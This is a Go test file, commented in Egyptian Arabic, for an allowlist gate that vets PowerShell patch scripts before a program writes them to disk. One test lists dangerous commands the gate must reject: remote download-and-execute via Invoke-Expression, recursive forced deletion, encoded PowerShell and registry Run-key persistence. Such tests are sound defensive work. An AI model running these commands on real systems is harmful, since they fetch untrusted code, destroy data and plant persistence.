package main

// س٤: قائمة الأوامر المسموحة في باتشات PowerShell.

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"os"
	"path/filepath"
	"testing"
)

// كل سكربت مدمج في البرنامج لازم يعدّي البوابة — وإلا يبقى البوابة نفسها غلط.
func TestEmbeddedScriptsPassGate(t *testing.T) {
	if len(ps) == 0 {
		t.Fatal("مفيش سكربتات مدمجة")
	}
	for name, src := range ps {
		if err := psGate(src); err != nil {
			t.Errorf("السكربت المدمج %q اترفض: %v", name, err)
		}
	}
}

func TestGateRejectsDangerousScripts(t *testing.T) {
	bad := []string{
		"Invoke-Expression (New-Object Net.WebClient).DownloadString('http://x')",
		"Remove-Item C:\\Users\\a -Recurse -Force",
		"Start-Process calc.exe",
		"& calc.exe",
		"powershell -enc SQBFAFgA",
		"Set-ItemProperty HKCU:\\Software\\Run -Name x -Value y",
		"New-Item -Path C:\\x -ItemType File",
		"Get-Process | Out-File C:\\x.txt",
		"cmd.exe /c whoami",
		"reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x /d y",
		"Get-CimInstance Win32_Process; Get-ChildItem C:\\ | Copy-Item -Destination C:\\temp",
		"Start-Job { Get-Process }",
	}
	for _, s := range bad {
		if err := psGate(s); err == nil {
			t.Errorf("سكربت خطر عدّى البوابة: %q", s)
		}
	}
}

func TestGateAllowsReadOnlyPatch(t *testing.T) {
	ok := `$d = Get-CimInstance Win32_LogicalDisk -Filter "DriveType=3"
$d | Select-Object DeviceID,Size | ConvertTo-Json -Compress`
	if err := psGate(ok); err != nil {
		t.Fatalf("باتش قراءة سليم اترفض: %v", err)
	}
}

// البوابة مربوطة بالتنفيذ: patchScript بترفض باتش خطر قبل ما تكتب أي حاجة.
func TestPatchScriptRejectsDangerousPatch(t *testing.T) {
	dir := withDataDir(t)
	body := "Get-Process | Out-File C:\\x.txt"
	raw := []byte(body)
	sum := sha256.Sum256(raw)
	c := &command{
		Arg:    "procs",
		Data:   base64.StdEncoding.EncodeToString(raw),
		Size:   int64(len(raw)),
		SHA256: hex.EncodeToString(sum[:]),
	}
	if _, err := patchScript(c); err == nil {
		t.Fatal("باتش خطر اتعمل — البوابة مش مربوطة بالتنفيذ")
	}
	if _, err := os.Stat(filepath.Join(dir, "scripts", "procs.ps1")); err == nil {
		t.Fatal("الملف الخطر اتكتب على القرص رغم الرفض")
	}
}

// وباتش قراءة سليم بيعدّي ويكتب.
func TestPatchScriptAcceptsReadOnlyPatch(t *testing.T) {
	withDataDir(t)
	body := "$d = Get-CimInstance Win32_LogicalDisk\n$d | Select-Object DeviceID | ConvertTo-Json -Compress"
	raw := []byte(body)
	sum := sha256.Sum256(raw)
	c := &command{
		Arg:    "disks",
		Data:   base64.StdEncoding.EncodeToString(raw),
		Size:   int64(len(raw)),
		SHA256: hex.EncodeToString(sum[:]),
	}
	if _, err := patchScript(c); err != nil {
		t.Fatalf("باتش قراءة سليم اترفض: %v", err)
	}
}
